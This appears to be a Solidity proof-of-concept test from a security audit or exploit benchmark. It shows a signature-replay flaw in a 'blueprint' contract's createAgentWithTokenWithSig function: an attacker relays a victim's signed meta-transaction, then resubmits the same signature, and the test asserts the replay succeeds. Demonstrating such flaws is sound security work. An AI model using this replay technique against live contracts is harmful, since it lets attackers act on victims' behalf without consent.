// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_366_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // Configure mockToken as a zero-cost payment token for agent creation.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);

        uint256 victimPk = 0xA11CE;
        address victim = vm.addr(victimPk);
        _victim(victim);

        uint256 attackerPk = 0xB0B;
        address attacker = vm.addr(attackerPk);
        _attacker(attacker);

        bytes32 pid = keccak256("replay-project");
        string memory proposal = "base64proposal";
        string memory serverURL = "app.crestal.network";
        address privateWorker = address(0);

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(victimPk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.startPrank(attacker);

        // First call: legitimate gasless meta-transaction relayed by attacker.
        blueprint.createAgentWithTokenWithSig(pid, proposal, privateWorker, serverURL, address(mockToken), sig);

        // Replay attempt: reuse the exact same signature and projectId.
        bool replaySucceeded;
        try blueprint.createAgentWithTokenWithSig(pid, proposal, privateWorker, serverURL, address(mockToken), sig) {
            replaySucceeded = true;
        } catch {
            replaySucceeded = false;
        }

        vm.stopPrank();

        assertTrue(replaySucceeded, "signature replay failed");
    }
}
